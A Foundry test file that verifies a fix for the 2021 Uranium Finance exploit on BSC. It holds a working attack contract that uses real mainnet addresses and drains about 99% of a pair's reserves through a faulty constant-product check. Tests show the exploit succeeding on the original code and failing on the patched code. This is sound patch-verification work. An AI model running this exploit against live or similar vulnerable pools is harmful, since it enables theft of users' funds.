// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Uranium Finance exploit (BSC, April 2021).
//
// The fix (patch/fix.diff): in UraniumPair.swap() the K check multiplies the reserve
// product by 10000**2 (the scale of balance0Adjusted * balance1Adjusted) instead of
// 1000**2, so a swap can no longer shrink the pool's constant product to 1/100.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain contract's exact compiler settings; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2021-04-Uranium_exp --match-path test/Uranium_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IWBNBMin {
    function deposit() external payable;
}

interface IFactoryMin {
    function getPair(address tokenA, address tokenB) external view returns (address);
}

interface IPairMin {
    function token0() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
address constant URANIUM_FACTORY = 0xA943eA143cd7E79806d670f4a7cf08F8922a454F;
address constant PAIR = 0x9B9baD4c6513E0fF3fB77c739359D59601c7cAfF; // WBNB/BUSD UraniumPair

/// The DeFiHackLabs attack from test/Uranium_exp.sol (same calls, same constants),
/// moved into its own contract so it can run against both versions.
contract UraniumAttacker {
    function run() external payable {
        IWBNBMin(WBNB).deposit{value: 1 ether}();
        takeFunds(WBNB, BUSD, 1 ether);
        takeFunds(BUSD, WBNB, 1 ether);
    }

    function takeFunds(address token0, address token1, uint256 amount) internal {
        IPairMin pair = IPairMin(IFactoryMin(URANIUM_FACTORY).getPair(token1, token0));
        IERC20Min(token0).transfer(address(pair), amount);
        uint256 amountOut = (IERC20Min(token1).balanceOf(address(pair)) * 99) / 100;
        pair.swap(
            pair.token0() == token1 ? amountOut : 0,
            pair.token0() == token1 ? 0 : amountOut,
            address(this),
            new bytes(0)
        );
    }
}

contract UraniumPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x9b9bad4c6513e0ff3fb77c739359d59601c7caff.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 6_920_000);
        vm.label(PAIR, "UraniumPair");
        vm.label(WBNB, "WBNB");
        vm.label(BUSD, "BUSD");
    }

    function _applyPatch() internal {
        vm.etch(PAIR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _pairBalances() internal view returns (uint256 wbnb, uint256 busd) {
        wbnb = IERC20Min(WBNB).balanceOf(PAIR);
        busd = IERC20Min(BUSD).balanceOf(PAIR);
    }

    /// Control: on the original code two 1-token swaps take ~99% of both reserves.
    function test_vulnerable_exploitDrainsPair() public {
        (uint256 wbnbBefore, uint256 busdBefore) = _pairBalances();
        UraniumAttacker attacker = new UraniumAttacker();
        vm.deal(address(this), 1 ether);
        attacker.run{value: 1 ether}();

        uint256 wbnbStolen = IERC20Min(WBNB).balanceOf(address(attacker));
        uint256 busdStolen = IERC20Min(BUSD).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB", wbnbStolen, 18);
        emit log_named_decimal_uint("vulnerable: attacker BUSD", busdStolen, 18);
        (uint256 wbnbAfter, uint256 busdAfter) = _pairBalances();
        emit log_named_decimal_uint("vulnerable: pair WBNB before", wbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", wbnbAfter, 18);
        emit log_named_decimal_uint("vulnerable: pair BUSD before", busdBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair BUSD after", busdAfter, 18);

        assertGt(wbnbStolen, 16_000 ether, "vulnerable pair should lose its WBNB");
        assertGt(busdStolen, 8_500_000 ether, "vulnerable pair should lose its BUSD");
        assertLt(wbnbAfter, wbnbBefore / 50, "WBNB reserve drained to ~1%");
        assertLt(busdAfter, busdBefore / 50, "BUSD reserve drained to ~1%");
    }

    /// The patched pair: the same attack reverts on the first swap and the reserves stay.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 wbnbBefore, uint256 busdBefore) = _pairBalances();
        UraniumAttacker attacker = new UraniumAttacker();
        vm.deal(address(this), 1 ether);

        vm.expectRevert(bytes("UraniumSwap: K"));
        attacker.run{value: 1 ether}();

        (uint256 wbnbAfter, uint256 busdAfter) = _pairBalances();
        emit log_named_decimal_uint("patched: pair WBNB before", wbnbBefore, 18);
        emit log_named_decimal_uint("patched: pair WBNB after", wbnbAfter, 18);
        emit log_named_decimal_uint("patched: pair BUSD before", busdBefore, 18);
        emit log_named_decimal_uint("patched: pair BUSD after", busdAfter, 18);
        assertEq(wbnbAfter, wbnbBefore, "pair keeps its WBNB");
        assertEq(busdAfter, busdBefore, "pair keeps its BUSD");
        assertEq(IERC20Min(WBNB).balanceOf(address(attacker)), 0, "attacker gets no WBNB");
        assertEq(IERC20Min(BUSD).balanceOf(address(attacker)), 0, "attacker gets no BUSD");
    }

    /// The patch keeps honest swaps working: a 10 WBNB -> BUSD swap at the 0.16%-fee quote
    /// succeeds, k does not fall, and asking for 1% more than the quote is refused.
    function test_patched_honestSwapStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 10 ether);
        vm.startPrank(alice);
        IWBNBMin(WBNB).deposit{value: 10 ether}();

        IPairMin pair = IPairMin(PAIR);
        assertEq(pair.token0(), WBNB);
        (uint112 r0, uint112 r1,) = pair.getReserves();
        uint256 amountIn = 10 ether;
        // Uniswap V2 getAmountOut with Uranium's 0.16% fee (9984 / 10000).
        uint256 amountInWithFee = amountIn * 9984;
        uint256 quote = (amountInWithFee * r1) / (uint256(r0) * 10000 + amountInWithFee);

        IERC20Min(WBNB).transfer(PAIR, amountIn);
        vm.expectRevert(bytes("UraniumSwap: K"));
        pair.swap(0, (quote * 101) / 100, alice, new bytes(0));

        pair.swap(0, quote, alice, new bytes(0));
        vm.stopPrank();

        emit log_named_decimal_uint("patched: alice BUSD out for 10 WBNB", IERC20Min(BUSD).balanceOf(alice), 18);
        assertEq(IERC20Min(BUSD).balanceOf(alice), quote, "alice receives the quoted BUSD");
        (uint112 n0, uint112 n1,) = pair.getReserves();
        assertEq(uint256(n0), uint256(r0) + amountIn, "WBNB reserve grows by the input");
        assertEq(uint256(n1), uint256(r1) - quote, "BUSD reserve shrinks by the output");
        assertGe(uint256(n0) * n1, uint256(r0) * r1, "k does not decrease");
    }
}
